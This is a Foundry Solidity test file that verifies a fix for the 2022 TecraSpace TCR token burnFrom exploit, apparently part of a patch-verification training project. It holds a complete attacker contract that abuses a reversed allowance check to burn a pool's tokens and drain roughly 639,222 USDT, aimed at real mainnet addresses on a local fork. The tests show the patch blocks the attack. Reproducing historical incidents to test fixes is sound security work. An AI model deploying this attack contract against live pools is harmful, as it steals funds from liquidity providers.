// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the TecraSpace (TCR) burnFrom exploit (Feb 2022).
//
// The fix (patch/fix.diff): TcrToken.burnFrom() checks and decrements
// _allowances[from][msg.sender] (the allowance `from` granted to the caller) instead of
// the reversed _allowances[msg.sender][from]. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/TcrToken.sol) compiled
// with the on-chain contract's exact compiler settings, immutables carried over; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-02-TecraSpace_exp --match-path test/TecraSpace_patch.sol -vv

interface ITcr {
    function approve(address spender, uint256 amount) external;
    function burnFrom(address from, uint256 amount) external;
    function burn(uint256 amount) external;
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
    function allowance(address owner, address spender) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

interface IUsdt {
    function approve(address spender, uint256 value) external;
    function balanceOf(address account) external view returns (uint256);
}

interface IRouter {
    function swapExactETHForTokens(uint256 amountOutMin, address[] calldata path, address to, uint256 deadline)
        external
        payable;
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IPair {
    function sync() external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

address constant TCR = 0xE38B72d6595FD3885d1D2F770aa23E94757F91a1;
address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant POOL = 0x420725A69E79EEffB000F98Ccd78a52369b6C5d4;

/// The DeFiHackLabs attack from test/TecraSpace_exp.sol, moved into its own contract so
/// it can run against both versions.
contract TecraAttacker {
    function run() external payable {
        IUsdt(USDT).approve(ROUTER, type(uint256).max);
        ITcr(TCR).approve(ROUTER, type(uint256).max);
        ITcr(TCR).approve(POOL, type(uint256).max); // sets _allowances[this][pool]

        address[] memory path = new address[](3);
        path[0] = WETH;
        path[1] = USDT;
        path[2] = TCR;
        uint256 deadline = block.timestamp + 24 hours;
        IRouter(ROUTER).swapExactETHForTokens{value: address(this).balance}(1, path, address(this), deadline);

        uint256 poolTCRbalance = ITcr(TCR).balanceOf(POOL);
        ITcr(TCR).burnFrom(POOL, poolTCRbalance - 100_000_000);
        uint256 attackerTCRbalance = ITcr(TCR).balanceOf(address(this));
        IPair(POOL).sync();

        address[] memory path2 = new address[](2);
        path2[0] = TCR;
        path2[1] = USDT;
        IRouter(ROUTER).swapExactTokensForTokens(attackerTCRbalance, 1, path2, address(this), deadline);
    }
}

contract TecraSpacePatchTest is Test {
    uint256 constant SEED = 0.04 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xe38b72d6595fd3885d1d2f770aa23e94757f91a1.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 14_139_082 - 1);
        vm.label(TCR, "TCR");
        vm.label(USDT, "USDT");
        vm.label(ROUTER, "UniswapRouter");
        vm.label(POOL, "PairPool");
    }

    function _applyPatch() internal {
        vm.etch(TCR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attack burns the pool's TCR and drains its USDT.
    function test_vulnerable_poolDrainedOfUsdt() public {
        uint256 poolUsdtBefore = IUsdt(USDT).balanceOf(POOL);
        uint256 poolTcrBefore = ITcr(TCR).balanceOf(POOL);
        TecraAttacker attacker = new TecraAttacker();
        attacker.run{value: SEED}();

        uint256 profit = IUsdt(USDT).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: pool TCR before", poolTcrBefore, 8);
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 6);
        emit log_named_decimal_uint("vulnerable: pool USDT lost", poolUsdtBefore - IUsdt(USDT).balanceOf(POOL), 6);
        assertEq(profit, 639_222_253_258, "attacker drains ~639,222 USDT");
    }

    /// The patched token: the same attack reverts at burnFrom; the pool keeps its reserves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolUsdtBefore = IUsdt(USDT).balanceOf(POOL);
        uint256 poolTcrBefore = ITcr(TCR).balanceOf(POOL);
        uint256 supplyBefore = ITcr(TCR).totalSupply();

        TecraAttacker attacker = new TecraAttacker();
        vm.expectRevert(bytes("Allowance too low"));
        attacker.run{value: SEED}();

        emit log_named_decimal_uint("patched: pool USDT", IUsdt(USDT).balanceOf(POOL), 6);
        emit log_named_decimal_uint("patched: pool TCR", ITcr(TCR).balanceOf(POOL), 8);
        assertEq(IUsdt(USDT).balanceOf(POOL), poolUsdtBefore, "pool keeps its USDT");
        assertEq(ITcr(TCR).balanceOf(POOL), poolTcrBefore, "pool keeps its TCR");
        assertEq(ITcr(TCR).totalSupply(), supplyBefore, "nothing burned");
        assertEq(IUsdt(USDT).balanceOf(address(attacker)), 0, "attacker gets no USDT");
    }

    /// Directly: approving the victim no longer lets the caller burn the victim's tokens.
    function test_patched_selfApprovalCannotBurnOthers() public {
        _applyPatch();
        address attacker = makeAddr("attacker");
        uint256 poolTcr = ITcr(TCR).balanceOf(POOL);
        vm.startPrank(attacker);
        ITcr(TCR).approve(POOL, type(uint256).max);
        vm.expectRevert(bytes("Allowance too low"));
        ITcr(TCR).burnFrom(POOL, 1);
        vm.stopPrank();
        assertEq(ITcr(TCR).balanceOf(POOL), poolTcr, "pool balance untouched");
    }

    /// The patch keeps burnFrom working: a holder approves a spender, who burns within the
    /// allowance; the allowance is spent and an over-allowance burn reverts.
    function test_patched_burnFromWithApprovalWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 amount = 1_000_000;
        vm.prank(POOL); // fund alice from a real holder
        ITcr(TCR).transfer(alice, 10 * amount);

        vm.prank(alice);
        ITcr(TCR).approve(bob, 3 * amount);
        assertEq(ITcr(TCR).allowance(alice, bob), 3 * amount);

        uint256 supplyBefore = ITcr(TCR).totalSupply();
        vm.prank(bob);
        ITcr(TCR).burnFrom(alice, 2 * amount);

        assertEq(ITcr(TCR).balanceOf(alice), 8 * amount, "alice's tokens burned");
        assertEq(ITcr(TCR).totalSupply(), supplyBefore - 2 * amount, "supply reduced");
        assertEq(ITcr(TCR).allowance(alice, bob), amount, "allowance spent");
        assertEq(ITcr(TCR).allowance(bob, alice), 0, "no reversed allowance touched");

        vm.prank(bob);
        vm.expectRevert(bytes("Allowance too low"));
        ITcr(TCR).burnFrom(alice, 2 * amount);
    }
}
